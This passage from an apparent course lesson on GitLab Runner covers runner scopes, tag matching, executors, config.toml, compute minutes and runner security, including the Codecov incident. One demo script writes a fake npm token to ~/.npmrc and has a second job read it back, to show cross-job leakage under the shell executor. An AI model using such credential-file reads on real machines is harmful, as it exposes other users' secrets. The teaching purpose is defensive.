<li><strong>Protected runner</strong>: takes jobs only from protected branches (met in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-1-neu-da-hoc-gha">lesson 6.1</a>) or protected <strong>Git tags</strong> (version labels such as <code>v1.0</code>). A Git tag is not the runner tag discussed just above. The docs also offer an option to let it run merge request pipelines.</li>
<li><strong>Paused</strong>: takes no jobs at all.</li>
</ul>
<p>The two files below describe three imaginary runners and five jobs. <code>runners.yml</code> is a format I made up for the simulation, not GitLab configuration:</p>
<pre><code class="language-yaml">- ten: jgc-lab-mac
  pham_vi: project
  tags: [jgc-lab]
  chay_job_khong_tag: false
  protected: false
  paused: false
- ten: nhom-chung
  pham_vi: group
  tags: [linux, docker]
  chay_job_khong_tag: true
  protected: false
  paused: false
- ten: prod-deploy
  pham_vi: project
  tags: [deploy-prod]
  chay_job_khong_tag: false
  protected: true
  paused: false</code></pre>
<pre><code class="language-yaml">test:
  tags: [jgc-lab]
  script: [npm test]
lint:
  script: [npm run lint]
build-anh:
  tags: [linux, docker]
  script: [./ci/build.sh]
huan-luyen:
  tags: [docker, gpu]
  script: [./ci/train.sh]
deploy:
  tags: [deploy-prod]
  script: [./ci/deploy.sh]</code></pre>
<p><code>01-ghep-runner.mjs</code> reads both and says who takes each job and, if nobody does, why:</p>
<pre><code class="language-javascript">// Which runner takes which job? Usage: node 01-ghep-runner.mjs viec.yml runners.yml
import fs from 'node:fs';
import yaml from 'js-yaml';

const doc = (tep) =&gt; yaml.load(fs.readFileSync(tep, 'utf8'));
const [tepViec = 'viec.yml', tepRunner = 'runners.yml'] = process.argv.slice(2);
const viec = doc(tepViec);
const runners = doc(tepRunner);
console.log('MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/runners/configure_runners');
console.log(&#96;khoá cấp cao của &#36;{tepViec}: &#36;{Object.keys(viec).join(', ')}&#96;);
const danhRieng = ['stages', 'default', 'variables', 'include', 'workflow'];
const jobs = Object.entries(viec).filter(([k]) =&gt; !danhRieng.includes(k) &amp;&amp; !k.startsWith('.'));

// Returns '' if the runner can take it, otherwise the reason it is rejected
function lyDoLoai(runner, tags, nhanhBaoVe) {
  if (runner.paused) return 'đang tạm dừng';
  if (runner.protected &amp;&amp; !nhanhBaoVe) return 'runner protected, nhánh không được bảo vệ';
  if (tags.length === 0) return runner.chay_job_khong_tag ? '' : 'không chạy job không tag';
  const thieu = tags.filter((t) =&gt; !runner.tags.includes(t));
  return thieu.length ? &#96;thiếu tag &#36;{thieu.join(',')}&#96; : '';
}

for (const [nhanh, baoVe] of [['feature/dat-phong', false], ['main', true]]) {
  console.log(&#96;== pipeline trên &#36;{nhanh} (&#36;{baoVe ? 'được bảo vệ' : 'không bảo vệ'})&#96;);
  for (const [ten, job] of jobs) {
    const tags = job.tags ?? viec.default?.tags ?? [];
    const kq = runners.map((r) =&gt; [r.ten, lyDoLoai(r, tags, baoVe)]);
    const nhan = kq.filter(([, lyDo]) =&gt; !lyDo).map(([r]) =&gt; r);
    console.log(&#96;&#36;{ten.padEnd(11)} [&#36;{tags}] → &#36;{nhan.length ? nhan.join(', ') : 'PENDING, không runner nào nhận'}&#96;);
    if (!nhan.length) for (const [r, lyDo] of kq) console.log(&#96;    &#36;{r}: &#36;{lyDo}&#96;);
  }
}</code></pre>
<pre><code class="language-bash">node 01-ghep-runner.mjs viec.yml runners.yml</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/runners/configure_runners
khoá cấp cao của viec.yml: test, lint, build-anh, huan-luyen, deploy
== pipeline trên feature/dat-phong (không bảo vệ)
test        [jgc-lab] → jgc-lab-mac
lint        [] → nhom-chung
build-anh   [linux,docker] → nhom-chung
huan-luyen  [docker,gpu] → PENDING, không runner nào nhận
    jgc-lab-mac: thiếu tag docker,gpu
    nhom-chung: thiếu tag gpu
    prod-deploy: runner protected, nhánh không được bảo vệ
deploy      [deploy-prod] → PENDING, không runner nào nhận
    jgc-lab-mac: thiếu tag deploy-prod
    nhom-chung: thiếu tag deploy-prod
    prod-deploy: runner protected, nhánh không được bảo vệ
== pipeline trên main (được bảo vệ)
test        [jgc-lab] → jgc-lab-mac
lint        [] → nhom-chung
build-anh   [linux,docker] → nhom-chung
huan-luyen  [docker,gpu] → PENDING, không runner nào nhận
    jgc-lab-mac: thiếu tag docker,gpu
    nhom-chung: thiếu tag gpu
    prod-deploy: thiếu tag docker,gpu
deploy      [deploy-prod] → prod-deploy</div>
<p>Four lessons from the output ("thiếu tag" = missing tag, "không bảo vệ" = not protected):</p>
<ul>
<li><code>lint</code> has no tag, so it lands on <code>nhom-chung</code>, the only runner willing to take bare jobs. You did <em>not choose</em> the machine and do not know what is on it.</li>
<li><code>huan-luyen</code> asks for <code>docker</code> and <code>gpu</code>. <code>nhom-chung</code> has <code>docker</code> but no <code>gpu</code>: still rejected.</li>
<li><code>deploy</code> is pending on branch <code>feature/dat-phong</code> and runs on <code>main</code>. That is a protected runner doing its job.</li>
<li>A pending job is not a failed job. There is no log to read, so you go and read configuration.</li>
</ul>
<p>The simulation ignores: runner scope, free capacity, locking a runner to projects and the merge request pipeline option.</p>
<p>Unlike Jenkins: Jenkins labels accept expressions such as <code>linux &amp;&amp; !gpu</code> or <code>mac || linux</code>. A GitLab <code>tags</code> list only means "AND".</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Pending? 1</span><span class="lz-t">is a runner online</span><span class="lz-d">Open Settings → CI/CD → Runners. If you expect a shared runner, check that "Turn on instance runners for this project" is on.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">the job's tags</span><span class="lz-d">Include tags inherited from default. The runner needs all of them.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">untagged job?</span><span class="lz-d">It needs a runner this project can use, with Run untagged jobs ticked. Lab 0.1: instance runners off, runner jgc-lab-mac (tag jgc-lab) refuses, so pending.</span></div>
<div class="lz-step"><span class="lz-k">4</span><span class="lz-t">protected, paused</span><span class="lz-d">Is your branch protected; is the runner paused.</span></div>
<div class="lz-step"><span class="lz-k">5</span><span class="lz-t">is there room</span><span class="lz-d">concurrent and limit may be full.</span></div>
</div>
<div class="pitfall co-tieu-de"><p><strong>Trap — removing the tags so the job stops being pending.</strong> Without tags the job does run, but on any runner that accepts bare jobs: perhaps one without Docker, or another team's machine. A deploy job that loses its tag may run on a machine that must not hold secrets. Avoid it: find the real reason for rejection, fix the tag on the job or the runner, and ask the runner owner before changing anything.</p></div>

<h3>Executors: one job, four kinds of box</h3>
<p>You pick the executor when you register a runner. It decides where <code>script</code> runs and what a job can see of the previous one.</p>
<table>
<thead><tr><th>Executor</th><th>Where the job runs</th><th>Does image: apply?</th><th>Traces between jobs</th><th>Good for</th></tr></thead>
<tbody>
<tr><td>shell</td><td>Directly on the runner machine, as the runner's user</td><td>No</td><td>Easily left behind</td><td>A dedicated machine for a special task, trusted code only</td></tr>
<tr><td>docker</td><td>A separate container per job</td><td>Yes</td><td>New container filesystem; volumes persist</td><td>The common choice for web CI</td></tr>
<tr><td>kubernetes</td><td>A pod per job in a cluster</td><td>Yes</td><td>New pod</td><td>A company that already has a cluster and many jobs</td></tr>
<tr><td>docker-autoscaler / instance</td><td>Machines created on demand</td><td>Depends on the type</td><td>Depends on configuration</td><td>Strongly varying load (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-10-2-co-gian">lesson 10.2</a>)</td></tr>
</tbody>
</table>
<p>Something older guides rarely say: on the current Executors page, <strong>shell</strong> (with SSH, VirtualBox, Parallels, Custom) is in <em>maintenance mode</em> (security fixes only), and Docker Machine is <em>deprecated</em>. The recommended group is Kubernetes, Docker, Docker Autoscaler and Instance. You will still meet shell runners in old projects.</p>

<h3>Shell executor: the shared bench</h3>
<p>The shell executor runs commands on the machine itself. If you want <code>npm</code>, Node must be installed there first. All jobs share one operating system user, so they share the home folder and any logged-in tools. The docs say it plainly: running jobs with shell executors is generally unsafe.</p>
<p><code>03-sach-ban.mjs</code> shows the consequence with real bash. Project A's job writes a <em>fake</em> token into <code>~/.npmrc</code> (the npm config file). Then project B's job tries to read it:</p>
<pre><code class="language-javascript">// Two jobs on the SAME home folder (shell style) and on a NEW home folder per job.
import fs from 'node:fs';
import path from 'node:path';
import { spawnSync } from 'node:child_process';

console.log('MÔ PHỎNG (không phải GitLab Runner; không có container) — bash thật, thư mục tạm');
const goc = fs.mkdtempSync(path.join(process.cwd(), 'tam-'));
const jobA = 'echo "//registry.example/:_authToken=GIA-CHI-DE-THU" &gt; "$HOME/.npmrc"';
const jobB = 'if [ -f "$HOME/.npmrc" ]; then echo "doc duoc: $(cat "$HOME/.npmrc")"; else echo "khong co .npmrc"; fi';

function chay(lenh, nha) {
  fs.mkdirSync(nha, { recursive: true });
  const r = spawnSync('bash', ['-euo', 'pipefail', '-c', lenh],
    { encoding: 'utf8', env: { PATH: process.env.PATH, HOME: nha } });
  return (r.stdout + r.stderr).trim();
}

try {
  console.log('== kiểu shell: hai dự án chung một người dùng, một HOME');
  chay(jobA, path.join(goc, 'may-chung'));
  console.log(&#96;job của dự án B: &#36;{chay(jobB, path.join(goc, 'may-chung'))}&#96;);

  console.log('== kiểu dùng một lần: mỗi job một HOME mới, xong thì xoá');
  chay(jobA, path.join(goc, 'job-1'));
  fs.rmSync(path.join(goc, 'job-1'), { recursive: true });
  console.log(&#96;job của dự án B: &#36;{chay(jobB, path.join(goc, 'job-2'))}&#96;);
} finally {
  fs.rmSync(goc, { recursive: true, force: true });
}</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab Runner; không có container) — bash thật, thư mục tạm
== kiểu shell: hai dự án chung một người dùng, một HOME
job của dự án B: doc duoc: //registry.example/:_authToken=GIA-CHI-DE-THU
== kiểu dùng một lần: mỗi job một HOME mới, xong thì xoá
job của dự án B: khong co .npmrc</div>
<p>Same commands, only the place differs ("doc duoc" = could read it, "khong co" = not there). The simulation creates no container; it only models the idea "a new home folder per job".</p>

<h3>Docker executor: one container per job</h3>
<p>With the Docker executor the runner creates a container from the job's <code>image</code>. Next to it is a <strong>helper container</strong> (used by the runner to fetch code and handle cache and artifacts). If the job declares <code>services</code> (companion services, such as PostgreSQL for tests), each one is another container (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-5-services-lich">lesson 7.5</a>).</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Prepare</div><div class="lz-nsub">Pull images according to pull_policy, start services.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Helper: fetch</div><div class="lz-nsub">Get the repository, restore cache and artifacts.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Container from the job's image</div><div class="lz-nsub">Runs before_script, script, then after_script.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Helper: send results</div><div class="lz-nsub">Save cache, upload artifacts. The job container is discarded.</div></div></div>
</div>
<p>The runner's settings live in <code>config.toml</code> (TOML is a <code>key = value</code> config format). Here is a sample to read; the token is fake text. The authoring machine parsed it with Python's <code>tomllib</code> to make sure the syntax is valid:</p>
<pre><code class="language-text">concurrent = 2        # whole machine: at most 2 jobs at once
check_interval = 3    # seconds between two requests for work (default 3)

[[runners]]
  name = "jgc-lab-mac"
  url = "https://gitlab.com/"
  token = "TOKEN_GIA_CHI_DE_MINH_HOA"
  executor = "docker"
  limit = 1           # this runner only: 1 job (0 = no limit)
  [runners.docker]
    image = "node:22"
    privileged = false
    pull_policy = ["always"]
    volumes = ["/cache"]
    allowed_images = ["node:*", "alpine:*"]</code></pre>
<p>The script <code>06-toml.py</code> below reads the sample (saved as <code>config-mau.toml</code> in the same folder) and prints the key names itself. The two output lines come from this script, not from GitLab Runner ("khoa cap cao" = top-level keys):</p>
<pre><code class="language-python"># read config-mau.toml and print the key names (needs Python 3.11 or newer)
import tomllib

with open("config-mau.toml", "rb") as f:
    cfg = tomllib.load(f)

print("khoa cap cao:", ", ".join(cfg))
print("runners[0].docker:", ", ".join(cfg["runners"][0]["docker"]))</code></pre>
<div class="out">khoa cap cao: concurrent, check_interval, runners
runners[0].docker: image, privileged, pull_policy, volumes, allowed_images</div>
<table>
<thead><tr><th>Key</th><th>Meaning</th><th>Remember</th></tr></thead>
<tbody>
<tr><td><code>concurrent</code></td><td>Maximum simultaneous jobs for the <em>whole</em> runner process (all <code>[[runners]]</code> entries)</td><td>Like executor count, but set on the runner machine</td></tr>
<tr><td><code>limit</code></td><td>A cap for one runner entry</td><td>0 (default) means no own limit</td></tr>
<tr><td><code>check_interval</code></td><td>Seconds between requests for work</td><td>Default 3</td></tr>
<tr><td><code>pull_policy</code></td><td><code>always</code>, <code>if-not-present</code> (pull only if missing), <code>never</code></td><td>Default <code>always</code></td></tr>
<tr><td><code>privileged</code></td><td>The container gets nearly host-level privileges</td><td>Keep <code>false</code>; building images is <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-1-registry">lesson 8.1</a></td></tr>
<tr><td><code>volumes</code></td><td>Folders mounted into job containers</td><td>They persist between builds</td></tr>
<tr><td><code>allowed_images</code></td><td>Image patterns jobs are allowed to use</td><td>A fence for runners with many users</td></tr>
</tbody>
</table>
<p>If your file says <code>check_interval = 0</code>, it does not mean "ask non-stop": per the docs, a value of 0 or lower means the default is used.</p>
<p><strong>A new container does not mean everything is new.</strong> Folders listed in <code>volumes</code> (such as <code>/cache</code>) live across jobs, and the project's source folder may also be reused between runs. What is certainly new is the container's own filesystem, for example a file you write into <code>/tmp</code>.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — setting <code>pull_policy = "if-not-present"</code> on a shared runner to make jobs faster.</strong> The security docs warn: someone without permission to pull a private image can still use the copy already on the machine, pulled by another person's job. Avoid it: on multi-user runners use <code>always</code> (or <code>never</code> with a controlled, preloaded set of images).</p></div>

<h3>Kubernetes executor: one pod per job</h3>
<p><strong>Kubernetes</strong> (a system that orchestrates containers across machines) has the <strong>pod</strong> (a group of containers running together) as its smallest unit. A runner with this executor does not run the job itself: it asks the cluster for one pod per job, containing a <code>build</code> container (the job's image), a <code>helper</code> container, and one container per service. The pod is cleaned up afterwards.</p>
<pre><code class="language-text">[[runners]]
  executor = "kubernetes"
  [runners.kubernetes]
    namespace = "gitlab-runner"
    image = "node:22"</code></pre>
<p>(This snippet was not run — the authoring machine has no cluster and no GitLab Runner.) A namespace is a named compartment for cluster resources. The runner must be granted rights (RBAC, role-based access control) to create and delete pods. Clusters will be covered in depth in the <a href="/courses/kubernetes">Kubernetes</a> course; Jenkins agents on a cluster appeared in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-2-k8s-agent">lesson 3.2</a>.</p>

<h3>GitLab.com runners versus self-hosted runners</h3>
<p><strong>Hosted runners</strong> are instance runners GitLab operates for GitLab.com. <strong>Self-managed / self-hosted</strong> runners are the ones you install and look after. The figures below were read on docs.gitlab.com on 08/12/2026; reopen the page before relying on them:</p>
<table>
<thead><tr><th></th><th>Hosted on GitLab.com</th><th>Self-hosted</th></tr></thead>
<tbody>
<tr><td>Job machine</td><td>A separate VM per job, deleted after it runs</td><td>As you configure it</td></tr>
<tr><td>Choosing size</td><td>By tag, e.g. <code>saas-linux-small-amd64</code> (default for untagged jobs, when the project has instance runners on), <code>saas-linux-medium-amd64</code></td><td>Tags you define</td></tr>
<tr><td>No image declared</td><td>Default image <code>ruby:3.1</code> (a Node project must set <code>image</code>)</td><td>The image set in <code>config.toml</code></td></tr>
<tr><td>Cost</td><td>Counted in compute minutes; a Free namespace gets 400 per month</td><td>Machine, power, plus patching and disk cleanup</td></tr>
<tr><td>Reaching an internal network</td><td>No</td><td>Yes, if the machine sits in it</td></tr>
</tbody>
</table>
<p><strong>Compute minutes</strong> equal job duration in seconds divided by 60, times the machine's cost factor: small is 1, medium is 2. Time spent pending is not counted. A back-of-the-envelope calculation with <em>assumed</em> durations; replace them with your own measurements:</p>
<pre><code class="language-javascript">// Compute minutes = job seconds / 60 * cost factor of the machine size
console.log('ƯỚC LƯỢNG (số giây là giả định) — công thức theo docs.gitlab.com/ci/pipelines/compute_minutes');
const heSo = { 'saas-linux-small-amd64': 1, 'saas-linux-medium-amd64': 2 };
const pipeline = [
  { job: 'test', giay: 120, may: 'saas-linux-small-amd64' },
  { job: 'smoke', giay: 60, may: 'saas-linux-small-amd64' },
  { job: 'build-anh', giay: 240, may: 'saas-linux-medium-amd64' },
];
let tong = 0;
for (const { job, giay, may } of pipeline) {
  const phut = (giay / 60) * heSo[may];
  tong += phut;
  console.log(&#96;&#36;{job.padEnd(10)} &#36;{giay} giây x hệ số &#36;{heSo[may]} = &#36;{phut} phút&#96;);
}
console.log(&#96;một pipeline: &#36;{tong} phút&#96;);
console.log(&#96;hạn mức 400 phút/tháng chứa được: &#36;{Math.floor(400 / tong)} pipeline&#96;);
console.log(&#96;nhóm 5 người, mỗi người push 4 lần/ngày, 22 ngày: &#36;{5 * 4 * 22} pipeline = &#36;{5 * 4 * 22 * tong} phút&#96;);</code></pre>
<div class="out">ƯỚC LƯỢNG (số giây là giả định) — công thức theo docs.gitlab.com/ci/pipelines/compute_minutes
test       120 giây x hệ số 1 = 2 phút
smoke      60 giây x hệ số 1 = 1 phút
build-anh  240 giây x hệ số 2 = 8 phút
một pipeline: 11 phút
hạn mức 400 phút/tháng chứa được: 36 pipeline
nhóm 5 người, mỗi người push 4 lần/ngày, 22 ngày: 440 pipeline = 4840 phút</div>
<p>Under these assumptions, a five-person SWP391 team would go far past 400 minutes. Ways out: run fewer unnecessary jobs (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-4-rules">lesson 6.4</a>), use cache (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-2-cache-artifacts">lesson 7.2</a>), or register the team's own runner.</p>

<h3>Attacker's view: a runner executes code other people write</h3>
<p>The GitLab Runner security docs say that someone with the Developer role on a project can already compromise the runner host, on purpose or by accident, because they can write commands in <code>.gitlab-ci.yml</code>. An attacker who takes over such an account aims at three things: secret variables, <code>CI_JOB_TOKEN</code> (a temporary token GitLab gives each job), and the network the runner can see.</p>
<p>Secrets can leak without any account takeover. Real incident: <strong>Codecov, 2021</strong> — the Bash Uploader script that many pipelines downloaded and ran was modified to send CI environment variables out, and customers had to rotate all their CI secrets. Lesson: a command fetched from the internet is also a stranger's code running on your runner.</p>
<ul>
<li>Deploy runner: its own project runner, protected, its own tag, no bare jobs.</li>
<li>No <code>privileged</code> on shared runners; if you must, use isolated, single-use VMs.</li>
<li>Prefer the docker or kubernetes executor over shell.</li>
<li>A runner token (glrt prefix) is a secret: whoever copies it can set up an impostor runner and take your jobs.</li>
</ul>
<p>Branch protection and runner isolation continue in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-4-bao-mat-gitlab">lesson 8.4</a>.</p>

<h3>Try it step by step on your lab</h3>
<p><strong>Step 1 — read the runner configuration without exposing the token.</strong></p>
<pre><code class="language-bash">#!/usr/bin/env bash
# run inside jgc-lab/lab; mask the token line before printing it
docker compose exec runner &#92;
  sed -E 's/^([[:space:]]*token = ).*/&#92;1"***"/' /etc/gitlab-runner/config.toml
docker compose exec runner gitlab-runner --version
docker compose logs --tail 20 runner</code></pre>
<p>The <code>sed</code> command in it was tried on the sample file above (on the authoring machine, without Docker). The token line becomes stars:</p>
<div class="out">concurrent = 2        # cả máy: tối đa 2 job cùng lúc
check_interval = 3    # giây, giữa hai lần hỏi việc (mặc định 3)

[[runners]]
  name = "jgc-lab-mac"
  url = "https://gitlab.com/"
  token = "***"
  executor = "docker"
  limit = 1           # riêng runner này: 1 job (0 = không giới hạn)
  [runners.docker]
    image = "node:22"
    privileged = false
    pull_policy = ["always"]
    volumes = ["/cache"]
    allowed_images = ["node:*", "alpine:*"]</div>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no GitLab Runner and may not use Docker) — on your machine you should see:</strong> the runner's config with <code>executor = "docker"</code>, a <code>[runners.docker]</code> section with <code>image</code>, only stars on the token line; the version command prints the running release; recent logs show no authentication errors. <strong>Done when:</strong> you can point out your runner's executor, default image, <code>privileged</code> and <code>concurrent</code> values.</p></div>
<p><strong>Step 2 — see the new container and a job stuck on tags.</strong> Save this as <code>jgc-lab/thu-runner.gitlab-ci.yml</code>:</p>
<pre><code class="language-yaml">default:
  image: node:22
  tags: [jgc-lab]

stages: [mot, hai]

de-lai:
  stage: mot
  script:
    - echo "dau vet" &gt; /tmp/dau-vet.txt
    - ls /tmp/dau-vet.txt

tim-lai:
  stage: hai
  script:
    - test ! -e /tmp/dau-vet.txt &amp;&amp; echo "container moi, khong con dau vet"

sai-tag:
  stage: hai
  tags: [jgc-lab, gpu]
  script:
    - echo "dong nay khong chay tren runner cua lab"</code></pre>
<p>First, save <code>01-ghep-runner.mjs</code> and <code>runners.yml</code> from the "Tags choose the runner" section into <code>jgc-lab</code>. Then predict with the simulation, from <code>jgc-lab</code>: <code>node 01-ghep-runner.mjs thu-runner.gitlab-ci.yml runners.yml</code></p>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/runners/configure_runners
khoá cấp cao của thu-runner.gitlab-ci.yml: default, stages, de-lai, tim-lai, sai-tag
== pipeline trên feature/dat-phong (không bảo vệ)
de-lai      [jgc-lab] → jgc-lab-mac
tim-lai     [jgc-lab] → jgc-lab-mac
sai-tag     [jgc-lab,gpu] → PENDING, không runner nào nhận
    jgc-lab-mac: thiếu tag gpu
    nhom-chung: thiếu tag jgc-lab,gpu
    prod-deploy: runner protected, nhánh không được bảo vệ
== pipeline trên main (được bảo vệ)
de-lai      [jgc-lab] → jgc-lab-mac
tim-lai     [jgc-lab] → jgc-lab-mac
sai-tag     [jgc-lab,gpu] → PENDING, không runner nào nhận
    jgc-lab-mac: thiếu tag gpu
    nhom-chung: thiếu tag jgc-lab,gpu
    prod-deploy: thiếu tag jgc-lab,gpu</div>
<p>Then send it to the real GitLab:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# run inside jgc-lab/labflow; use a trial branch, leave main alone
git switch -c thu-6-3
cp ../thu-runner.gitlab-ci.yml .gitlab-ci.yml
git commit -am "ci: thu runner va tag"
git push -u origin thu-6-3</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson — on your machine you should see:</strong> <code>de-lai</code> green; <code>tim-lai</code> green with the log line "container moi, khong con dau vet" (new container, no trace left); <code>sai-tag</code> stays pending because no runner has tag <code>gpu</code>. <strong>Done when:</strong> exactly those three results. If <code>tim-lai</code> is red, check whether your runner is a shell executor, or whether <code>volumes</code> mounts <code>/tmp</code>.</p></div>
<p><strong>Step 3 — clean up and go back to <code>main</code>.</strong> After step 2 you are still on branch <code>thu-6-3</code>, where the project's <code>.gitlab-ci.yml</code> has been replaced by the trial file. Forget this and your next lesson's commits land there. When you have seen the results: cancel job <code>sai-tag</code> in the web UI, then run inside <code>jgc-lab/labflow</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# done looking, job sai-tag cancelled in the web UI: go back to main
git switch main
# optional: delete the trial branch locally and on GitLab
git branch -D thu-6-3
git push origin --delete thu-6-3</code></pre>
<p>Only <code>git switch main</code> is required; <code>.gitlab-ci.yml</code> returns to the <code>main</code> version. The last two commands delete the trial branch; skip them if you want to keep it. <code>git branch -D</code> deletes even an unmerged branch, so type the name correctly.</p>
<p>The authoring machine ran the commands of steps 2 and 3 on a temporary repository (the remote was a local repository, not GitLab). <code>shellcheck</code> on the three command files of steps 1, 2 and 3 printed no warnings.</p>

<h3>cuongthai.com: is a runner needed</h3>
<p>Today the site runs on one VPS with Docker Compose, images are built on a home machine, deploys are a script run by hand, and GitHub Actions only lints and type-checks. Nothing forces adding a GitLab Runner. Above all, do not install a build runner on the production VPS: that machine once ran out of RAM while building, and a CI job would compete with PostgreSQL for RAM and disk.</p>
<p>A self-hosted runner is worth it when: builds need a stronger machine or exceed the minute quota; jobs must reach an internal network; or the customer does not allow code to run on outside machines. If the site ever moved to GitLab, the home build machine is the natural runner candidate, while the deploy runner must be separate and protected.</p>

<h3>How companies do it</h3>
<ul>
<li>A platform team runs shared group runners and publishes the <em>list of tags</em> to use. Your job is to pick the right tag, not to register a new runner.</li>
<li>Production runners are separate and protected; deploys need manual approval (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-2-environments">lesson 8.2</a>).</li>
<li>Runner versions are upgraded on a plan. The GitLab UI flags runners that fall behind with an upgrade recommendation.</li>
<li><code>config.toml</code> holds the token, so it is never committed verbatim.</li>
<li>Typical intern tasks: "a job is pending, take a look", "move this job to the Linux runner", "the runner machine's disk is full". The first two are solvable with the five-step list above.</li>
</ul>

<h3>What interviewers ask</h3>
<p><strong>1. (Intern) How do instance, group and project runners differ?</strong><br>Sample answer: which projects can use them and who manages them; instance runners use a fair usage queue, group and project runners use FIFO. Follow-up: "why not FIFO for shared runners?" (one project with many jobs would block everyone). Common mistake: thinking "shared" is a kind of executor.</p>
<p><strong>2. (Intern) A job stays pending. What do you check?</strong><br>Sample answer: runner online; all tags present; for untagged jobs whether the runner accepts them; protected versus branch; paused; room under concurrent/limit. Follow-up: "why not just remove the tags?". Common mistake: saying "rerun the pipeline" without a cause.</p>
<p><strong>3. (1–2 years) Shell or docker executor?</strong><br>Sample answer: docker, for one container per job, tools declared in <code>image</code>, fewer shared traces; shell only for special tasks with trusted code, and it is in maintenance mode. Follow-up: "is the docker executor perfect isolation?" (no: privileged, docker.sock and shared volumes all punch holes). Common mistake: claiming "containers are safe".</p>
<p><strong>4. (3+ years) How would you design runners for many teams?</strong><br>Sample answer: separate by trust level; single-use, autoscaled build runners; protected, narrow-scope deploy runners; a tag convention; limit images with <code>allowed_images</code>; measure time spent pending. Follow-up: "why not one big runner fleet for everything?" Common mistake: talking only about performance and forgetting secrets.</p>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol>
<li>In <code>jgc-lab</code>, create <code>runners.yml</code>, <code>viec.yml</code> and <code>01-ghep-runner.mjs</code> as above and run <code>node 01-ghep-runner.mjs viec.yml runners.yml</code>.</li>
<li>Add tag <code>gpu</code> to runner <code>nhom-chung</code> in <code>runners.yml</code>. Predict which line changes, then rerun.</li>
<li>Set <code>paused: true</code> on <code>nhom-chung</code> and explain why job <code>lint</code> is pending.</li>
<li>Do Steps 1 and 2 from the "Try it" section on the real lab; then do Step 3: cancel job <code>sai-tag</code> and <code>git switch main</code>.</li>
</ol><p><strong>Done when:</strong> in step 2, <code>huan-luyen</code> moves from PENDING to <code>nhom-chung</code>; in step 3, <code>lint</code> becomes PENDING; on GitLab, <code>tim-lai</code> is green and <code>sai-tag</code> does not run; finally <code>git branch --show-current</code> prints <code>main</code>.</p></div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Instance runner</span><span class="v">A runner for every project of the GitLab installation, shared by fair usage.</span></div>
<div class="kv"><span class="k">FIFO</span><span class="v">First in, first out: how group and project runners order jobs.</span></div>
<div class="kv"><span class="k">Tag</span><span class="v">The runner must have every tag the job declares.</span></div>
<div class="kv"><span class="k">Protected runner</span><span class="v">Takes jobs only from protected branches or protected Git tags (not runner tags).</span></div>
<div class="kv"><span class="k">Executor</span><span class="v">How the runner creates the environment for a job.</span></div>
<div class="kv"><span class="k">pull_policy</span><span class="v">When the runner downloads a fresh image.</span></div>
<div class="kv"><span class="k">Compute minutes</span><span class="v">The unit of the hosted runner quota.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
<li>The runner calls out for work; GitLab hands over a job only when a fitting runner asks.</li>
<li>The three scopes are instance, group and project; a machine holding secrets belongs in the narrowest.</li>
<li>A runner needs every tag; an untagged job needs a runner willing to take bare jobs.</li>
<li>The docker executor gives each job a container, but volumes and the source folder may survive.</li>
<li>The shell executor shares one machine, is in maintenance mode, and should run trusted code only.</li>
<li>Hosted runners save maintenance but have a minute quota; with self-hosted ones, security is on you.</li>
</ul>

<a class="link-card" href="https://docs.gitlab.com/ci/runners/runners_scope/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">GitLab Docs — Manage runners (scopes)</span><span class="lc-sub">Who can create instance, group and project runners, and which queue shares the jobs.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/runners/configure_runners/" target="_blank" rel="noopener">
  <span class="lc-ico">🏷</span>
  <span class="lc-body"><span class="lc-title">GitLab Docs — Configure runners</span><span class="lc-sub">Tag rules, untagged jobs, protected runners, timeouts.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/runner/executors/" target="_blank" rel="noopener">
  <span class="lc-ico">📦</span>
  <span class="lc-body"><span class="lc-title">GitLab Runner — Executors</span><span class="lc-sub">Compares executors and shows the current support status of each.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/runner/security/" target="_blank" rel="noopener">
  <span class="lc-ico">🔒</span>
  <span class="lc-body"><span class="lc-title">GitLab Runner — Security</span><span class="lc-sub">Risks of shell, privileged, pull_policy and shared runners.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/runners/hosted_runners/" target="_blank" rel="noopener">
  <span class="lc-ico">☁️</span>
  <span class="lc-body"><span class="lc-title">GitLab Docs — Hosted runners</span><span class="lc-sub">Size tags, single-use VMs and limits of GitLab.com runners.</span></span>
</a>
<a class="link-card" href="https://about.codecov.io/security-update/" target="_blank" rel="noopener">
  <span class="lc-ico">⚠️</span>
